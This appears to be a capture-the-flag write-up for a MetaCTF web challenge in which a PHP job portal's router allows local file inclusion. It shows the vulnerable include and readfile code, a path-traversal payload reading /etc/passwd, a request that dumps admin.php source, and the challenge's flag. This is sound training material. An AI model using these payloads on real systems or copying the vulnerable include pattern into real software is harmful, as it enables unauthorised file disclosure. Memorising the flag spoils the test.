# Silly HR

## Category
Web (Local File Inclusion → source disclosure)

## Summary
HectoCorp's job portal is a small PHP app whose router is vulnerable to LFI,
and a secondary "resume" reader lets you dump arbitrary files *without* PHP
executing them. Reading `app/admin.php` reveals the flag, which is also the
admin passcode.

## Steps
1. Recon: `index.php` does `include "app/".$_GET["m"]` — path traversal
   (`?m=../../../../etc/passwd`) confirms LFI.
2. `app/resume.php` does `@readfile('./'.$_GET["f"])`, echoing raw file bytes.
   So `?m=resume.php&f=app/admin.php` prints the PHP source (not executed).
3. `app/admin.php` hardcodes:
   ```php
   $flag = 'MetaCTF{ugh_why_all_of_my_file_upload_implementations_are_so_vulnerable}';
   if (isset($_GET["pwd"]) && $_GET["pwd"] == $flag) { echo $flag; }
   ```
4. (Optional) Submit `?m=admin.php&pwd=<flag>` → "Welcome!" + flag.

## Reproduce
```bash
python3 MetaCTF/SillyHR/solve.py --target http://host1.metaproblems.com:4725
```

## Flag
MetaCTF{ugh_why_all_of_my_file_upload_implementations_are_so_vulnerable}
